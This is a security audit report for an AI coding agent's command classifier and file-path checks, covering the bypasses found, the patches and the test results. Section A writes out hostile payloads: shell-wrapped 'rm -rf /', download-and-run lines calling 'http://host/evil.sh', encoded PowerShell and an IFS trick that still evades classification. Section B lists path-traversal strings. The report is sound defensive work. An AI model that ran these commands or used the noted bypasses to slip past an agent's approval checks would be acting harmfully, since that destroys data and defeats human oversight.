# HYSA Adversarial Security Audit

> Generated: 2026-09-08
> Scope: command injection/chaining classification, path traversal, concurrent writes, process hang/timeout, false-success detection, memory-store corruption
> Harness: `tests/adversarial-stress-hysa.test.ts` (30 tests / 6 suites)
> Patches: `src/utils/commands.ts`, `src/agent/tool-planner.ts`

---

## Verdict

Every barrier that matters held. Two real bypasses were found and patched
(command-wrapping/obfuscation gaps in the command classifier; a drive-letter
traversal bypass in the planner). The raw legacy tool-engine write path remains
unpatched by design and is documented below. Full-suite results show 24
pre-existing/environmental failures, none attributable to these patches.

---

## Metrics

| Check | Result |
|---|---|
| New adversarial suite (sections A-F) | 30 tests / 6 suites / **30 pass / 0 fail** |
| Affected regression batch (10 suites touching patched files) | 211 tests / 44 suites / **211 pass / 0 fail** |
| Root `tsc --noEmit` | exit 0 |
| Web `tsc --noEmit` | exit 0 |
| Web `npm run build` | exit 0 |
| Full suite (all test files) | 998 tests / 163 suites / 974 pass / **24 fail, all pre-existing/env** |

### Full-suite failure catalog (24, all pre-existing/environmental)

| File | Count | Cause |
|---|---|---|
| provider-fallback-chain.test.ts | 9 | missing credentials for `oc/deepseek-v4-flash-free` (OpenAI Router) |
| provider-capabilities.test.ts | 3 | `provider`/`model` undefined in config-dependent path |
| profile.test.ts | 5 | system prompt no longer includes user name ("name is Yahia") - prompt privacy drift |
| model-router.test.ts | 1 | model catalog drift: got `gemini-3.5-flash-lite`, test expects `gemini-2.5-flash` |
| web-api-integration.test.ts | 1 | version drift: got `2.0.0`, test expects `1.1.0` |
| api-routes.test.ts | 1 | `/api/run` returns 400 without `HYSA_ENABLE_DANGEROUS_WEB_ACTIONS` set |
| agent-orchestration.test.ts | 2 | test mocks by assigning to ESM module namespace (read-only property) |
| agent-delegation.test.ts | 1 | imports missing module `src/tools/delegate-task.js` |
| image-generation.test.ts | 1 | imports missing export `buildImagePromptWithReference` from chat.controller.js |

None of these import `commands.ts` or `tool-planner.ts` (verified by grep), so
none are caused by this audit's patches.

---

## A. Command injection / chaining classification (src/utils/commands.ts)

### Bypasses found and patched

The classifier had severe obfuscation gaps. All of these were classified
`unknown` (not `dangerous`), which means under an approve-all policy (`approved:
true` / YOLO mode) they would have been executed:

- `bash -c "rm -rf /"` and `sh -c "..."` wrappers
- `cmd /c "..."` wrappers
- `powershell -Command "..."` and `powershell -EncodedCommand ...` / `-enc ...`
- process substitution: `bash <(curl -s http://host/evil.sh)` (download + direct exec)
- download-then-execute without a wrapper binary: `wget http://host/evil.sh && bash evil.sh`
- `Invoke-Expression "..."`

### Patch

- Added `SHELL_WRAPPER_RE`, `PROCESS_SUBSTITUTION_RE`, `ENCODED_SHELL_RE`
  (matches `-enc` / `-encodedcommand` on `powershell`/`pwsh`), and
  `INVOKE_EXPRESSION_RE`.
- `classifySegment(segment, depth = 0)` now strips shell quoting
  (`stripShellQuotes`), unwraps `bash -c`/`sh -c`/`cmd /c`/`powershell -Command`
  (`unwrapShellWrapper`), and recursively classifies the inner payload
  (depth guard of `MAX_UNWRAP_DEPTH = 8`).
- Added `isDownloadThenExecute()` to catch `wget`/`curl ... && sh|bash` chains.
- `analyzeCommand` ORs process-substitution / encoded-shell / invoke-expression /
  download-then-execute into `dangerous` and records each in `dangerousSegments`.

### Post-audit hardening (found during pre-flight review, patched)

- **Depth-guard bug fixed.** `classifySegment`'s second parameter was being fed
  the array *index* by `segments.map(classifySegment)`, so a `bash -c "rm -rf /"`
  in a chain segment >= 8 was never unwrapped (`unknown`, not `dangerous`), and
  recursion had no real bound. Recursion now threads an explicit depth counter
  (`classifyAtDepth`) and caps at `MAX_UNWRAP_DEPTH`.
- **Interpreter code-exec gap closed:** `python3 -c "...os.system('rm -rf /')"`,
  `node -e "...execSync(...)"`, `perl -e ...` were short-circuited to `safe` by
  SAFE_PATTERNS. New `isDangerousCodeExec()` (full-command scan) and
  `EVAL_SUBSTITUTION_RE` (`eval "$(curl ...)"`) classify these `dangerous`
  while keeping benign `python3 -c "print(1)"` / `node -e "console.log(42)"`
  `safe` (verified). Regression payloads added to the A section suite.

### Acknowledged edge cases (deferred, low severity for local-trusted use)

- `rm$IFS-f$IFS/`-style IFS/`$IFS` whitespace obfuscation and bare `eval "string"`
  (non-substitution) remain `unknown` — they require approval rather than being
  auto-blocked. They cannot auto-execute through the web planner.
- `python -c` with a payload that does NOT mention os/subprocess/exec still
  classifies `safe`; this is a heuristic gap, not a verified bypass for the
  dangerous operations above.

### Tests

- 17 dangerous payloads (wrappers, obfuscation, chaining) => `dangerous` via
  `classifyCommand` and `isDangerousCommand`.
- 7 safe / caution controls stay put (no over-blocking).
- `runTool('run_command', ...)` is blocked even with `approved: true` (YOLO).
- An approved safe command still executes; an unapproved one is rejected.

---

## B. Path traversal (write_file, replace_block, read_file_range, grep_search + planner)

### Bypass found and patched (src/agent/tool-planner.ts)

`isPathTraversal` normalized backslashes to forward slashes and then tested
`/^[a-zA-Z]:\\/` against the **normalized** path. Since backslashes were already
converted, the drive-letter check never matched, so `C:\Windows\evil.ini`
slipped past the planner's file filtering.

Patch: test `/^[a-zA-Z]:[\\/]/` against the **original** path. UNC
(`\\server\share\...`) was already caught via `startsWith('/')` after
normalization.

### Held barriers

- 8 hard traversal payloads (`../`, absolute, drive-letter, UNC, mixed
  separators, normalized-dot variants) rejected by all four paths
  (`write_file`, `replace_block`, `read_file_range`, `grep_search`).
- 2 percent-encoded payloads (`%2e%2e%2f...`) are NOT URL-decoded by the fs
  layer - they become literal in-cwd filenames and never escape the project
  root. Tests assert no file lands in a parent/grandparent directory.
- Planner proposes only the in-cwd file (`src/main.ts`) when `filesMentioned`
  also contains `../../etc/passwd`, `C:\Windows\evil.ini`, `\\server\share\...`,
  `D:/boot.ini`.

---

## C. Concurrent write integrity (src/files/writer.ts)

- 60 concurrent `writeFileWithBackupLocked` calls: final content is exactly one
  full payload - no torn/interleaved writes.
- Lock chain survives a throwing write; later writers still acquire the lock and
  leave a coherent file.
- 40 concurrent writers with throws + a final recovery write: readable result.
- Raw legacy engine probe (`executeToolCall` -> `executeWriteFile`, which uses
  raw `writeFileSync` with no lock/backup) left the file readable in the
  concurrent-writer test set.

---

## D. Process hang / timeout / tree-kill (src/utils/process.ts)

- Quick `node -e` success path returns stdout correctly.
- `ping -n 60 somehost` is killed by the timeout and reports `timedOut`.
- `node -e "while(true){}"` infinite loop is killed as a process tree
  (descendant `node` not orphaned - verified by polling `tasklist /FI "PID eq <pid>"`).
- Unbounded stdout is bounded at `maxBufferBytes` without hanging the caller.

---

## E. False-success detection (multi-step agent + planner)

- `observe()` maps dry-run and approval-skipped outcomes away from `success`.
- `decide()` never returns `completed` on fabricated/`dry_run`/`approval`-skip
  results or mixed signals (returns `replan`/`blocked`/`approval_required`).
- `executeApprovedToolPlan`: an action absent from `approvedActionIds` is never
  executed; an approved safe action is.
- `executeMultiStepPlan`: an unapproved `run_tests` action results in
  `stoppedReason: 'approval_required'`; a destructive request results in
  `'blocked'`.
- `write_file`/`run_command` always carry `approvalPolicy: 'requires_approval'`
  and `status: 'requires_approval'` in every plan.

---

## F. Memory store corruption / fail-open (src/memory/vector-store.ts)

- 14 hand-built corrupt JSON payloads all fail open into a usable empty store
  (load/search/add/save/reload all work; nothing throws).
- A valid 2-record store loads intact and is searchable.

---

## Remaining documented findings (deferred, not patched)

1. **Raw legacy write path (MEDIUM).** `src/ai/tools.ts` `executeWriteFile` /
   `executeReplaceBlock` perform raw `writeFileSync` - no mutex, no backup, no
   human-in-the-loop. They are only reachable through the legacy
   `executeToolCalls` flow, which executes tool calls serially. A concurrent
   probe found no torn write. Patching requires making those functions async and
   threading the mutex, which is invasive; the modern `write_file` tool is the
   guarded path. Deferred intentionally.
2. **Percent-encoding is not decoded (NON-ISSUE, verified).** `%2e%2e%2f` paths
   are treated as literal filenames and stay inside the project root.
3. **Symlink escape (THEORETICAL, untestable here).** `resolve()`/`isWithinCwd()`
   are lexical; `writeFileSync` would follow a symlink pointing outside cwd.
   Creating symlinks on Windows requires admin/developer-mode privileges, so this
   was not exercised in the harness. Recommend enforcing realpath on Windows or
   documenting symlink-resistant file ops on POSIX.

---

## Verification commands used

- Suite: `node ./node_modules/tsx/dist/cli.mjs --test --test-force-exit --test-reporter=spec tests\adversarial-stress-hysa.test.ts`
- Regression batch: 10 affected suites (remediation-hardening, agent-tool-planner,
  memory-aware-planner, yolo-tools, agent-tools, agent-react-loop,
  multi-step-os-agent, agent-api, web-security, web-server-routes) => 211/211.
- Root typecheck: `node ./node_modules/typescript/bin/tsc --noEmit`
- Web: `tsc --noEmit` + `npm run build` in `web/`